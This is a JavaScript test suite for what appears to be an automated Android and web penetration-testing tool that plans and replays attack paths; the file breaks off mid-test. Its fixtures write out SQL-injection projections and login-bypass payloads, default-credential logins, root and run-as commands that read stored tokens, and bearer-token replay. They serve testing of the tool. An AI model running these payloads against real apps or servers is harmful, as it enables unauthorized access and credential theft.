import assert from "node:assert/strict";
import http from "node:http";
import test from "node:test";
import { buildAttackFactGraph, describeManualStep, deterministicPaths, evaluateAndroidEvidence, executeAttackPath, executeHelperStep, executeHttpStep, generateAttackPaths, graphPrompt, parseFridaLog, pathIsFullyExecutable, redactFridaLog, relevantAndroidLog, replaceExpiredBearer, shouldPlanAttackPaths, stepCommand } from "../src/review/attack-paths.js";
import { applyCredentialBinding, composeAttackLeads, entriesForCredentialBinding, harvestStepProduces, proposeExpandedPaths } from "../src/review/attack-path-compose.js";
import { templatePaths } from "../src/review/attack-path-templates.js";

const review = { partial: { apk: { package: "com.example.app" } } };
const graph = { nodes: [], summary: { package: "com.example.app" } };

const projectionStep = {
  kind: "provider",
  target: "content://com.example.app.items",
  action: "Send the baseline column set back with a broken injection fragment: `adb shell content query --uri content://com.example.app.items --projection \"1'\"` to force a SQL error path.",
  safety: "read_only",
  expected_evidence: "Error text naming a table, column, or SQL statement from the provider database.",
};

const schemaStep = {
  kind: "provider",
  target: "content://com.example.app.items",
  action: "Use the leaked identifiers to dump the schema: `adb shell content query --uri content://com.example.app.items --projection \"name,sql FROM sqlite_master--\"`.",
  safety: "read_only",
  expected_evidence: "The CREATE statements and database file name for the provider's SQLite store.",
};

const baselineStep = {
  kind: "provider",
  target: "content://com.example.app.items",
  action: "Run a baseline query and note the returned projection.",
  safety: "read_only",
  expected_evidence: "A working cursor plus the column list the provider exposes.",
};

const fileStep = {
  kind: "provider",
  target: "content://com.example.app/../../../../data/data/com.example.app/databases/",
  action: "Retrieve the raw database bytes through the traversal provider.",
  safety: "read_only",
  expected_evidence: "Downloaded file opens as SQLite and contains the tables named in the previous step.",
};

test("template library produces executable cleartext, deep-link, and activity chains", () => {
  const templateGraph = {
    nodes: [
      { id: "package:com.example.app", type: "package", label: "com.example.app" },
      { id: "component:activities:com.example.app.AdminActivity", type: "activity", label: "com.example.app.AdminActivity", exported: true },
      { id: "deeplink:example://open", type: "deep_link", label: "example://open" },
      { id: "endpoint:http://api.acme.test/items", type: "endpoint", label: "http://api.acme.test/items" },
    ],
    edges: [{ from: "deeplink:example://open", to: "component:activities:com.example.app.AdminActivity", type: "reaches" }],
    summary: { package: "com.example.app" },
  };
  const templateDocument = {
    findings: [{
      title: "Cleartext endpoint",
      impact: "The app references http://api.acme.test/items for its data API.",
      evidence: [{ path: "http://api.acme.test/items", claim: "The APK references this cleartext endpoint." }],
    }],
  };
  const paths = templatePaths({ graph: templateGraph, review, context: {}, document: templateDocument });
  assert.equal(paths.length, 3);
  for (const item of paths) {
    assert.equal(item.steps.length, 2);
    assert.equal(pathIsFullyExecutable(item, { review, graph: templateGraph }), true);
  }
  assert.match(paths[0].title, /cleartext transport/);
  assert.match(paths[1].title, /deep link/);
  assert.match(paths[2].title, /exported activity/);
});

test("deterministic chains with executable steps are accepted", () => {
  const item = {
    origin: "deterministic",
    steps: [
      { kind: "http", target: "https://example.test/api/items", action: "Request the endpoint.", safety: "read_only" },
      { kind: "http", target: "https://example.test/api/items/2", action: "Request a neighboring object.", safety: "read_only" },
    ],
  };
  assert.equal(pathIsFullyExecutable(item, { review, graph }), true);
});

test("fast attack-path generation does not call the planner", async () => {
  const out = await generateAttackPaths({
    review,
    context: {},
    document: { findings: [] },
    dynamic: null,
    graph,
    planner: "fast",
    llm: null,
  });
  assert.equal(out.model, null);
  assert.equal(out.warning, null);
  assert.deepEqual(out.paths, []);
});

test("provider steps keep the projection payload from the action", () => {
  const command = stepCommand(projectionStep, review, graph);
  assert.match(command, /content query --uri 'content:\/\/com\.example\.app\.items'/);
  assert.match(command, /--projection/);
  assert.match(command, /1/);
  assert.ok(command.includes("sqlite_master") === false);
});

test("schema steps keep the injected projection", () => {
  const command = stepCommand(schemaStep, review, graph);
  assert.match(command, /--projection/);
  assert.match(command, /sqlite_master/);
});

test("a directory traversal cannot be reported as a database copy", () => {
  assert.equal(stepCommand(fileStep, review, graph), "");
});

test("a false boolean condition succeeds only when it returns zero rows", () => {
  const falseStep = {
    kind: "adb",
    target: "com.example.app",
    action: "adb shell 'content query --uri \"content://com.example.app/accounts\" --where \"x'\\'' OR '\\''1'\\''='\\''2'\\''-- -\"'",
    expected_evidence: "The true condition returns 3 row(s) and the false condition returns 0.",
  };
  assert.equal(evaluateAndroidEvidence(falseStep, "No result found.")?.status, "succeeded");
  assert.equal(evaluateAndroidEvidence(falseStep, "Row: 0 _id=1, owner=alice")?.status, "failed");
});

test("device logcat that never names the app is not deep-link evidence", () => {
  const noise = [
    "D TrafficStats: tagSocket(6) with statsTag=0xffffffff, statsUid=-1",
    "W GoogleTagManager: Failed to connect to ad.doubleclick.net/0.0.0.0:80",
    "W GoogleTagManager: Failed to connect to www.googleadservices.com/0.0.0.0:443",
  ].join("\n");
  assert.deepEqual(relevantAndroidLog(noise, "com.sample.app"), []);
  const useful = relevantAndroidLog(`${noise}\nI ActivityTaskManager: START u0 {act=android.intent.action.VIEW dat=sample://oauth/ cmp=com.sample.app/.OAuthActivity}`, "com.sample.app");
  assert.equal(useful.length, 1);
  assert.match(useful[0], /OAuthActivity/);
});

test("command injection requires observed shell identity output", () => {
  const injectionStep = {
    kind: "adb",
    target: "com.example.app",
    action: "adb shell logcat -d -t 500",
    expected_evidence: "Shell identity output such as uid=... gid=..., proving the injected command ran.",
  };
  assert.equal(evaluateAndroidEvidence(injectionStep, "Starting: Intent { cmp=com.example.app/.DebugActivity }")?.status, "failed");
  const success = evaluateAndroidEvidence(injectionStep, "01-01 00:00:00 I/Test: uid=10123(u0_a123) gid=10123(u0_a123)");
  assert.equal(success?.status, "succeeded");
  assert.match(success?.matched || "", /uid=10123\(u0_a123\) gid=10123\(u0_a123\)/);
});

test("SQL errors satisfy SQL-error evidence even when the command reports an error", () => {
  const result = evaluateAndroidEvidence(
    projectionStep,
    "Error while accessing provider:com.example.app\nandroid.database.sqlite.SQLiteException: unrecognized token: \"' FROM items\"",
  );
  assert.equal(result?.status, "succeeded");
});

test("plain rows do not satisfy SQL-error evidence", () => {
  const result = evaluateAndroidEvidence(projectionStep, "Row: 0 id=1, name=alpha");
  assert.equal(result?.status, "failed");
});

test("baseline rows satisfy cursor evidence", () => {
  const result = evaluateAndroidEvidence(baselineStep, "Row: 0 id=1, name=alpha");
  assert.equal(result?.status, "succeeded");
});

test("schema rows satisfy schema evidence", () => {
  const result = evaluateAndroidEvidence(
    schemaStep,
    "Row: 0 name=items, sql=CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT)",
  );
  assert.equal(result?.status, "succeeded");
});

test("provider rows do not satisfy file-read evidence", () => {
  const result = evaluateAndroidEvidence(fileStep, "Row: 0 id=1, name=alpha");
  assert.equal(result?.status, "failed");
});

test("directory file-read guidance does not suggest a provider query as a copy", () => {
  const guidance = describeManualStep(fileStep, { review, graph });
  assert.equal(guidance.commands.some((command) => /content query/i.test(command)), false);
  assert.ok(guidance.tips.some((tip) => /directory cannot be copied/i.test(tip)));
});

test("XSS marker evidence requires the marker in the observation output", () => {
  const xssStep = {
    action: "adb shell logcat -d -t 200",
    expected_evidence: "A marker such as HELIOSCAN_XSS appears in logcat or the UI dump.",
  };
  assert.equal(evaluateAndroidEvidence(xssStep, "generic logcat output").status, "failed");
  assert.equal(evaluateAndroidEvidence(xssStep, "chromium: CONSOLE HELIOSCAN_XSS").status, "succeeded");
});

test("adb steps never nest adb shell inside the device shell", () => {
  const step = {
    kind: "adb",
    target: "component:activities:com.example.app/.AdminActivity",
    action: "adb shell uiautomator dump /sdcard/admin_ui.xml && adb shell cat /sdcard/admin_ui.xml",
    safety: "read_only",
    expected_evidence: "The admin UI hierarchy.",
  };
  assert.equal(stepCommand(step, review, graph), "uiautomator dump /sdcard/admin_ui.xml && cat /sdcard/admin_ui.xml");
});

test("a provider query that returns no rows is a failed step", () => {
  const adminProviderStep = {
    kind: "provider",
    target: "content://com.example.app.provider",
    action: "adb shell content query --uri content://com.example.app.provider/notes --where \"owner='admin'\"",
    safety: "read_only",
    expected_evidence: "Admin-owned provider records.",
  };
  const result = evaluateAndroidEvidence(adminProviderStep, "No result found.");
  assert.equal(result?.status, "failed");
});

test("does not fabricate an admin path when the app has no admin activity", () => {
  const context = {
    apk: {
      package: "com.example.app",
      components: {
        activities: [{ name: "com.example.app.SplashActivity", exported: true }],
        providers: [
          { name: "androidx.core.content.FileProvider", exported: false, authorities: ["com.example.app.files"] },
          { name: "com.example.app.AdminProvider", exported: true, authorities: ["com.example.app.admin"] },
        ],
      },
    },
  };
  const document = {
    findings: [{
      id: "HI-01",
      title: "Exported Android components lack permission protection",
      impact: "An exported component can be launched.",
      evidence: [],
    }],
  };
  const paths = deterministicPaths({ nodes: [], edges: [], summary: { package: "com.example.app" } }, {
    review: { partial: { apk: context.apk } },
    context,
    document,
  });
  assert.equal(paths.some((path) => /admin activity/i.test(path.title)), false);
});

test("UI keyevent taps and placeholder preference edits are not attack-path steps", () => {
  const document = {
    findings: [
      {
        id: "FN-02",
        title: "Injection payload reached ssrf sink through app input",
        impact: "The app displayed an upstream response.",
        proof_of_concept: {
          type: "adb",
          code: "adb shell input keyevent 36 48\nadb shell input tap 433 747\nadb shell uiautomator dump --compressed /sdcard/window_dump.xml >/dev/null; cat /sdcard/window_dump.xml",
          expected_vulnerable: "Upstream status: 200",
        },
        dynamic_validation: {
          commands: [{ argv: ["shell", "am", "start", "-n", "com.example.app/.OtherActivity"] }],
        },
        evidence: [],
      },
      {
        id: "FN-05",
        title: "Authentication or secret state stored in shared preferences",
        impact: "A preference file was readable.",
        proof_of_concept: {
          type: "adb",
          code: "adb root\nadb shell \"cat /data/data/com.example.app/shared_prefs/<file>.xml\"\nadb shell monkey -p com.example.app 1",
        },
        evidence: [],
      },
    ],
  };
  const paths = deterministicPaths({ nodes: [], edges: [], summary: { package: "com.example.app" } }, {
    review: { partial: { apk: { package: "com.example.app" } } },
    context: { apk: { package: "com.example.app" } },
    document,
  });
  const actions = paths.flatMap((path) => (path.steps || []).map((step) => step.action)).join("\n");
  assert.equal(/keyevent|input tap|uiautomator|<file>|monkey/.test(actions), false);
});

test("normalizes su -c commands to a form the Android su binary accepts", () => {
  const command = stepCommand({
    kind: "adb",
    target: "com.example.app",
    action: "adb shell su -c 'grep -R -E \"token\" /data/data/com.example.app/shared_prefs'",
  }, review, graph);
  assert.equal(command, "su 0 sh -c 'grep -R -E \"token\" /data/data/com.example.app/shared_prefs'");
});

test("extracts and redacts Frida credentials and API requests", () => {
  const log = [
    JSON.stringify({ type: "api.request", method: "POST", url: "https://api.example.test/v1/session", headers: { Authorization: "Bearer secret-token-123456" } }),
    JSON.stringify({ type: "auth.token", key: "access_token", value: "secret-token-123456" }),
    JSON.stringify({ type: "telephony.getImei", value: "123456789012345" }),
    JSON.stringify({ type: "telephony.ready" }),
  ].join("\n");
  const captures = parseFridaLog(log);
  assert.ok(captures.credentials.includes("secret-token-123456"));
  assert.equal(captures.requests[0].url, "https://api.example.test/v1/session");
  assert.equal(captures.telephony.length, 1);
  const safe = redactFridaLog(log, captures);
  assert.equal(safe.includes("secret-token-123456"), false);
  assert.equal(safe.includes("123456789012345"), false);
});

test("web findings become executable baseline-and-replay chains", () => {
  const document = {
    findings: [{
      id: "CR-01",
      title: "Default credentials are accepted",
      severity: "critical",
      confidence: "high",
      impact: "Default credentials authenticate as admin.",
      proof_of_concept: {
        type: "http",
        safety: "state_changing",
        expected_vulnerable: "HTTP 302 to an authenticated page and a session cookie.",
        code: [
          "curl -sS -i 'http://target.test/Account/Login'",
          "curl -sS -i -X POST 'http://target.test/Account/Login' --data 'username=admin&password=admin'",
        ].join("\n"),
      },
      evidence: [{ path: "http://target.test/Account/Login", excerpt: "POST http://target.test/Account/Login\n\nHTTP 302 Location: /" }],
    }],
  };
  const paths = templatePaths({ graph: { nodes: [], summary: {} }, review: {}, context: {}, document });
  assert.equal(paths.length, 1);
  const [item] = paths;
  assert.equal(item.steps.length, 2);
  assert.equal(item.steps[0].method, "POST");
  assert.equal(item.steps[0].expect_no_location, true);
  assert.equal(item.steps[0].body, "username=helio-scan-invalid&password=invalid");
  assert.equal(item.steps[1].method, "POST");
  assert.equal(item.steps[1].body, "username=admin&password=admin");
  assert.ok(item.steps[1].accept_statuses.includes(302));
  assert.equal(pathIsFullyExecutable(item, { review: {}, graph: { nodes: [], summary: {} } }), true);
});

test("web evidence exposes a marker that the replay must contain", () => {
  const document = {
    findings: [{
      id: "HI-02",
      title: "Environment exposure",
      severity: "high",
      impact: "The endpoint returns environment metadata.",
      evidence: [{
        path: "http://target.test/api/audit/environment",
        excerpt: "GET /api/audit/environment\n\n{\"machine\":\"abc\",\"user\":\"root\"}",
      }],
    }],
  };
  const paths = templatePaths({ graph: { nodes: [], summary: {} }, review: {}, context: {}, document });
  assert.equal(paths.length, 1);
  assert.equal(paths[0].steps[1].expect_body, "\"machine\"");
});

test("manual SQL-injection curl restores the eaten quote in the replayed body", () => {
  const document = {
    findings: [{
      id: "CR-07",
      title: "SQL injection in the login endpoint bypasses authentication",
      severity: "critical",
      impact: "The login query is injectable.",
      proof_of_concept: {
        type: "http",
        safety: "state_changing",
        expected_vulnerable: "A session cookie or authenticated redirect is returned.",
        code: "curl -sS -i -X POST 'http://target.test/Account/Login' --data 'username='%20OR%201%3D1--&password=x'",
      },
      evidence: [{ path: "http://target.test/Account/Login", excerpt: "POST /Account/Login\n\nHTTP 302 Location: /" }],
    }],
  };
  const paths = templatePaths({ graph: { nodes: [], summary: {} }, review: {}, context: {}, document });
  assert.equal(paths.length, 1);
  assert.equal(paths[0].steps.length, 3);
  assert.equal(paths[0].steps[0].expect_no_location, true);
  assert.equal(paths[0].steps[1].expect_no_location, true);
  assert.match(paths[0].steps[1].body, /1%3D2/);
  assert.match(paths[0].steps[2].body, /1%3D1/);
  assert.equal(paths[0].steps[2].safety, "state_changing");
});

test("a credential replay that is rejected is failed and is not logged as a success", async () => {
  const server = http.createServer((request, response) => {
    const authorized = request.headers.authorization === "Bearer fresh-token";
    const status = request.url !== "/api/envelopes" ? 404 : authorized ? 200 : 401;
    response.writeHead(status, { "content-type": "application/json" });
    response.end(status === 200 ? "{\"ok\":true}" : "{\"error\":\"Authentication required.\"}");
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();
  try {
    const logs = [];
    const rejected = await executeAttackPath({
      path: {
        id: "AP-T01",
        title: "Replay credential",
        steps: [
          {
            kind: "http",
            target: `http://127.0.0.1:${port}/`,
            method: "GET",
            safety: "read_only",
            accept_any_status: true,
            action: "Record the baseline GET response for the same endpoint without the captured payload.",
          },
          {
            kind: "http",
            target: `http://127.0.0.1:${port}/api/envelopes`,
            method: "GET",
            safety: "read_only",
            accept_statuses: [200],
            action: "Replay the captured GET request.",
            expected_evidence: "The replay is accepted.",
            headers: { Authorization: "Bearer expired-token" },
          },
        ],
      },
      onEvent: (event) => logs.push(event),
    });
    assert.equal(rejected.steps[0].status, "failed");
    assert.equal(rejected.steps[0].http_status, 404);
    assert.equal(rejected.steps[1].status, "failed");
    assert.equal(rejected.steps[1].http_status, 401);
    assert.equal(rejected.status, "failed");
    assert.equal(logs.some((line) => line.level === "success"), false);
    assert.match(rejected.summary, /failed/i);

    const acceptedLogs = [];
    const accepted = await executeAttackPath({
      path: {
        id: "AP-T02",
        title: "Replay credential",
        steps: [
          {
            kind: "http",
            target: `http://127.0.0.1:${port}/api/envelopes`,
            method: "GET",
            safety: "read_only",
            accept_statuses: [401, 403],
            action: "Request the endpoint with no authentication.",
          },
          {
            kind: "http",
            target: `http://127.0.0.1:${port}/api/envelopes`,
            method: "GET",
            safety: "read_only",
            accept_statuses: [200],
            headers: { Authorization: "Bearer fresh-token" },
            action: "Replay the captured GET request.",
            expected_evidence: "The replay is accepted.",
          },
        ],
      },
      onEvent: (event) => acceptedLogs.push(event),
    });
    assert.equal(accepted.steps[0].status, "succeeded");
    assert.equal(accepted.steps[1].status, "succeeded");
    assert.equal(accepted.status, "succeeded");
    assert.equal(acceptedLogs.filter((line) => line.level === "success").length, 1);
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
});

test("an expired captured session is replaced by a login before replay", async () => {
  const server = http.createServer(async (request, response) => {
    if (request.method === "POST" && request.url === "/api/login") {
      const chunks = [];
      for await (const chunk of request) chunks.push(chunk);
      const body = JSON.parse(Buffer.concat(chunks).toString("utf8") || "{}");
      if (body.username !== "admin" || body.password !== "lab-password") {
        response.writeHead(401, { "content-type": "application/json" });
        response.end("{\"error\":\"Invalid username or password.\"}");
        return;
      }
      response.writeHead(200, { "content-type": "application/json" });
      response.end("{\"token\":\"fresh-session\"}");
      return;
    }
    response.writeHead(404);
    response.end();
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();
  try {
    const header = Buffer.from(JSON.stringify({ alg: "none" })).toString("base64url");
    const payload = Buffer.from(JSON.stringify({ username: "admin", exp: 1 })).toString("base64url");
    const session = { authorization: `Bearer ${header}.${payload}.x`, credentials: [] };
    const replaced = await replaceExpiredBearer(`http://127.0.0.1:${port}/api/envelopes`, session, {
      username: "admin",
      password: "lab-password",
    });
    assert.equal(replaced, true);
    assert.equal(session.authorization, "Bearer fresh-session");
    const current = Buffer.from(JSON.stringify({ username: "admin", exp: Math.floor(Date.now() / 1000) + 3600 })).toString("base64url");
    const live = { authorization: `Bearer ${header}.${current}.x`, credentials: [] };
    assert.equal(await replaceExpiredBearer(`http://127.0.0.1:${port}/api/envelopes`, live, {
      username: "admin",
      password: "lab-password",
    }), false);
    assert.match(live.authorization, /\.x$/);
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
});

test("credential replay compares the same endpoint with and without the credential", () => {
  const document = {
    findings: [{
      id: "FN-01",
      title: "Captured session credential replays outside the app",
      severity: "critical",
      impact: "GET http://lab.test/api/envelopes: HTTP 200 with the captured credential, HTTP 401 without it.",
      proof_of_concept: {
        type: "http",
        code: "curl -sS -i -X GET 'http://lab.test/api/envelopes' -H '<CAPTURED_AUTHORIZATION>'",
      },
      evidence: [{ excerpt: "{\"type\":\"credential_replay\"}" }],
    }],
  };
  const paths = templatePaths({ graph: { nodes: [], summary: {} }, review: {}, context: {}, document });
  assert.equal(paths.length, 1);
  assert.equal(paths[0].steps[0].target, "http://lab.test/api/envelopes");
  assert.deepEqual(paths[0].steps[0].accept_statuses, [401, 403]);
  assert.equal(paths[0].steps[0].accept_any_status, undefined);
  assert.equal(paths[0].steps[1].target, "http://lab.test/api/envelopes");
  assert.equal(paths[0].steps[1].expect_body, undefined);
  assert.match(paths[0].success_criteria, /rejects the request without the captured credential/);
});

test("HTTP replay sends a request body and accepts a redirect status", async () => {
  let receivedBody = "";
  const server = http.createServer((request, response) => {
    let body = "";
    request.on("data", (chunk) => { body += chunk; });
    request.on("end", () => {
      receivedBody = body;
      response.writeHead(302, { Location: "/", "Content-Type": "text/plain" });
      response.end("Logged in");
    });
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();
  try {
    const events = [];
    const result = await executeHttpStep({
      kind: "http",
      target: `http://127.0.0.1:${port}/Account/Login`,
      method: "POST",
      body: "username=admin&password=admin",
      action: "Replay the captured login request.",
      safety: "state_changing",
      accept_statuses: [200, 302],
      expect_body: "Logged in",
    }, { onEvent: (event) => events.push(event.message) });
    assert.equal(result.status, "succeeded");
    assert.equal(result.http_status, 302);
    assert.equal(receivedBody, "username=admin&password=admin");
    assert.ok(events.some((message) => message.includes("Body: username=admin&password=<redacted>")));
    assert.ok(events.some((message) => message.includes("Location: /")));
    const mismatch = await executeHttpStep({
      kind: "http",
      target: `http://127.0.0.1:${port}/Account/Login`,
      method: "POST",
      body: "username=admin&password=admin",
      action: "Replay the captured login request.",
      safety: "state_changing",
      accept_statuses: [200, 302],
      expect_body: "Welcome, admin",
    });
    assert.equal(mismatch.status, "failed");
    assert.match(mismatch.reason || "", /expected evidence marker/);
    const exact = await executeHttpStep({
      kind: "http",
      target: `http://127.0.0.1:${port}/Account/Login`,
      method: "POST",
      body: "username=admin&password=admin",
      action: "Replay the captured login request.",
      safety: "state_changing",
      accept_statuses: [200, 302],
      expect_body_exact: "Logged in",
    });
    assert.equal(exact.status, "succeeded");
    const exactMismatch = await executeHttpStep({
      kind: "http",
      target: `http://127.0.0.1:${port}/Account/Login`,
      method: "POST",
      body: "username=admin&password=admin",
      action: "Replay the captured login request.",
      safety: "state_changing",
      accept_statuses: [200, 302],
      expect_body_exact: "Logged",
    });
    assert.equal(exactMismatch.status, "failed");
    assert.match(exactMismatch.reason || "", /did not exactly match/);
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
});

const apiUrl = "https://api.acme.test/v1/notes/1";
const chainReview = { partial: { apk: { package: "com.example.app" } } };
const chainContext = {
  apk: { package: "com.example.app" },
  vault_entries: [{
    id: "vault-1",
    vaultId: "vault-1",
    kind: "token",
    label: "session token",
    source: "runtime",
    preview: "super-secret-preview",
  }],
};
const chainGraph = {
  nodes: [
    { id: `endpoint:${apiUrl}`, type: "endpoint", label: apiUrl },
    { id: "credential:vault-1", type: "credential", label: "session token", kind: "token" },
  ],
  edges: [],
  nodeIds: new Set([`endpoint:${apiUrl}`, "credential:vault-1"]),
  summary: { package: "com.example.app" },
};

test("debuggable storage and a known API compose an authenticated replay", () => {
  const document = {
    findings: [{
      id: "AP-01",
      title: "Debuggable application exposes private storage",
      severity: "high",
      impact: "run-as can read shared preferences",
    }],
  };
  const leads = composeAttackLeads({ document, context: chainContext, review: chainReview, graph: chainGraph });
  const composed = leads.find((item) => item.steps.some((step) => step.kind === "api-replay"));
  assert.ok(composed);
  assert.equal(composed.origin, "composed");
  assert.ok(composed.required_facts.includes("finding:AP-01"));
  assert.ok(composed.required_facts.includes(`endpoint:${apiUrl}`));
  assert.ok(composed.required_facts.includes("credential:vault-1"));
  assert.equal(composed.steps.find((step) => step.kind === "api-replay").target, apiUrl);
  assert.equal(JSON.stringify(composed).includes("super-secret-preview"), false);
  assert.equal(pathIsFullyExecutable(composed, { review: chainReview, graph: chainGraph, document, context: chainContext }), true);
});

test("an IDOR observation and a token replay the tampered object URL", () => {
  const tampered = "https://api.acme.test/v1/notes/2";
  const document = { findings: [{ id: "AP-02", title: "IDOR confirmed in API requests", impact: "Object-level authorization is missing." }] };
  const review = {
    ...chainReview,
    android_scan: {
      secondary_account_id: "acct-9",
      modules: [{
        id: "idor",
        status: "confirmed",
        observations: [{ type: "api.idor_result", method: "GET", url: apiUrl, tampered_url: `${tampered}?token=super-secret-preview`, status: "confirmed" }],
      }],
    },
  };
  const leads = composeAttackLeads({ document, context: chainContext, review, graph: chainGraph });
  const composed = leads.find((item) => /object identifiers/i.test(item.title));
  assert.ok(composed);
  assert.equal(composed.steps[1].target, "https://api.acme.test/v1/notes/acct-9");
  assert.equal(JSON.stringify(composed).includes("super-secret-preview"), false);
  assert.equal(pathIsFullyExecutable(composed, { review, graph: chainGraph, document, context: chainContext }), true);
});

test("storage replay ignores harness hosts and run-as id", () => {
  const harness = "http://host.docker.internal/";
  const document = {
    findings: [{
      id: "AP-01",
      title: "Debuggable application exposes private storage",
      impact: "run-as can read shared preferences",
      dynamic_validation: {
        commands: [
          { argv: ["shell", "run-as", "com.example.app", "id"] },
          { argv: ["shell", "run-as", "com.example.app", "cat", "/data/data/com.example.app/shared_prefs/auth.xml"] },
        ],
      },
    }],
  };
  const graph = {
    nodes: [
      { id: `endpoint:${harness}`, type: "endpoint", label: harness },
      { id: `endpoint:${apiUrl}`, type: "endpoint", label: apiUrl },
    ],
    edges: [],
    summary: { package: "com.example.app" },
  };
  const leads = composeAttackLeads({ document, context: chainContext, review: chainReview, graph });
  const composed = leads.find((item) => item.steps.some((step) => step.kind === "api-replay"));
  assert.ok(composed);
  assert.match(composed.steps[0].action, /shared_prefs\/auth\.xml/);
  assert.equal(composed.steps.find((step) => step.kind === "api-replay").target, apiUrl);
  assert.equal(JSON.stringify(composed).includes("host.docker.internal"), false);
});

test("composition does not invent hosts", () => {
  const document = {
    findings: [{ id: "AP-01", title: "Debuggable application exposes private storage", impact: "run-as can read shared preferences" }],
  };
  const leads = composeAttackLeads({
    document,
    context: { apk: { package: "com.example.app" } },
    review: chainReview,
    graph: { nodes: [], edges: [], summary: { package: "com.example.app" } },
  });
  assert.equal(/https?:\/\//i.test(JSON.stringify(leads)), false);
});

test("planner prompt allows authorized lateral movement and still rejects destructive host abuse", () => {
  const prompt = graphPrompt({
    graph: { summary: { package: "com.example.app" }, nodes: [], edges: [] },
    review: chainReview,
    context: {},
    document: { findings: [] },
    covered: [],
  });
  assert.match(prompt, /Authorized lateral movement/i);
  assert.match(prompt, /authorized target/i);
  assert.match(prompt, /destructive host/i);
  assert.match(prompt, /at least two/i);
  assert.doesNotMatch(prompt, /Do not propose destructive actions, persistence, lateral movement/);
  assert.equal(prompt.includes("super-secret-preview"), false);
});

test("auto planning runs when a composed chain already fills the deterministic set", () => {
  const filled = [{ origin: "deterministic" }, { origin: "deterministic" }, { origin: "deterministic" }];
  assert.equal(shouldPlanAttackPaths("fast", [{ origin: "composed" }, ...filled]), false);
  assert.equal(shouldPlanAttackPaths("auto", filled), false);
  assert.equal(shouldPlanAttackPaths("auto", [{ origin: "composed" }, ...filled]), true);
  assert.equal(shouldPlanAttackPaths("auto", []), true);
});

test("composed origin stays visible after generation", async () => {
  const document = {
    findings: [{
      id: "AP-01",
      title: "Debuggable application exposes private storage",
      severity: "high",
      impact: "run-as can read shared preferences",
    }],
  };
  const out = await generateAttackPaths({
    review: chainReview,
    context: chainContext,
    document,
    dynamic: null,
    graph: chainGraph,
    planner: "fast",
    llm: null,
  });
  const composed = out.paths.find((item) => item.origin === "composed");
  assert.ok(composed);
  assert.equal(composed.origin, "composed");
  assert.equal(out.paths.some((item) => item.origin === "proposed"), false);
  assert.equal(JSON.stringify(out.paths).includes("super-secret-preview"), false);
});

test("binder fills session auth from vault metadata and skips when nothing matches", async () => {
  const step = {
    kind: "api-replay",
    target: apiUrl,
    action: "Replay with the Authorization bearer token.",
    consumes: "session token",
  };
  const session = { credentials: [], authorization: null };
  const applied = await applyCredentialBinding({
    step,
    context: chainContext,
    review: chainReview,
    session,
    resolveVault: async () => "fixture-token-plaintext",
  });
  assert.equal(applied.applied, true);
  assert.equal(applied.source, "vault");
  assert.equal(session.authorization, "Bearer fixture-token-plaintext");
  assert.equal(JSON.stringify(applied).includes("fixture-token-plaintext"), false);
  const empty = { credentials: [], authorization: null };
  const missed = await applyCredentialBinding({
    step,
    context: { vault_entries: [{ id: "v2", kind: "high-entropy", label: "build id", source: "static" }] },
    review: chainReview,
    session: empty,
    resolveVault: async () => "should-not-be-used",
  });
  assert.equal(missed.applied, false);
  assert.match(missed.reason, /No vault or runtime credential/i);
  assert.equal(empty.credentials.length, 0);
  assert.equal(empty.authorization, null);
});

test("binder uses a live vault JWT when the context snapshot has none", async () => {
  const live = [{
    id: "vault-jwt",
    kind: "jwt",
    label: "captured header",
    source: "android-scan",
    metadata: { module: "auth_token", type: "auth.token" },
  }];
  const merged = entriesForCredentialBinding({ vault_entries: [{ kind: "embedded-flag", source: "source" }] }, live);
  assert.equal(merged[0].id, "vault-jwt");
  assert.equal(JSON.stringify(merged).includes("preview"), false);
  const session = { credentials: [], authorization: null };
  const applied = await applyCredentialBinding({
    step: {
      kind: "http",
      target: apiUrl,
      action: "Replay the captured GET request.",
      consumes: "the captured request",
      expected_evidence: "A captured bearer credential is accepted.",
    },
    context: { vault_entries: live },
    review: chainReview,
    session,
    resolveVault: async () => "fixture-jwt-value",
  });
  assert.equal(applied.applied, true);
  assert.equal(applied.source, "vault");
  assert.equal(session.authorization, "Bearer fixture-jwt-value");
  assert.equal(JSON.stringify(applied).includes("fixture-jwt-value"), false);
});

test("successful harvest enqueues a capped follow-up without storing the secret", () => {
  const parent = {
    id: "AP-L01",
    title: "Test whether private storage yields an authenticated API call",
    origin: "composed",
    expansion_depth: 0,
    required_facts: ["finding:AP-01", `endpoint:${apiUrl}`],
    steps: [
      {
        kind: "adb",
        target: "com.example.app",
        action: "adb shell 'run-as com.example.app cat /data/data/com.example.app/shared_prefs/auth.xml'",
        status: "succeeded",
        produces: "persisted authentication material",
        output: "<string name=\"auth_token\">should-not-leak</string>\nowner=42",
      },
      { kind: "api-replay", target: apiUrl, action: "Replay the known API.", status: "succeeded", produces: "authenticated API response" },
    ],
  };
  const harvest = harvestStepProduces(parent.steps, { hosts: new Set(["api.acme.test"]) });
  assert.equal(harvest.credential_captured, true);
  assert.ok(harvest.object_ids.includes("42"));
  assert.equal(JSON.stringify(harvest).includes("should-not-leak"), false);
  const followUps = proposeExpandedPaths({
    parent,
    harvest,
    document: { findings: [] },
    context: chainContext,
    review: chainReview,
    graph: chainGraph,
    existingPaths: [parent],
  });
  assert.ok(followUps.length >= 1);
  assert.equal(followUps[0].origin, "expanded");
  assert.equal(followUps[0].parent_path_id, "AP-L01");
  assert.equal(followUps[0].expansion_depth, 1);
  assert.equal(JSON.stringify(followUps).includes("should-not-leak"), false);
  assert.equal(pathIsFullyExecutable(followUps[0], { review: chainReview, graph: chainGraph }), true);
  const stopped = proposeExpandedPaths({
    parent: { ...parent, expansion_depth: 2 },
    harvest,
    document: { findings: [] },
    context: chainContext,
    review: chainReview,
    graph: chainGraph,
    existingPaths: [parent],
  });
  assert.equal(stopped.length, 0);
});

test("fact graph keeps idor URLs and omits credential values", () => {
  const graph = buildAttackFactGraph({
    review: {
      android_scan: {
        secondary_account_id: "acct-9",
        modules: [{
          id: "idor",
          observations: [{
            type: "api.idor_result",
            url: apiUrl,
            tampered_url: "https://api.acme.test/v1/notes/2?token=super-secret-preview",
            value: "super-secret-preview",
          }],
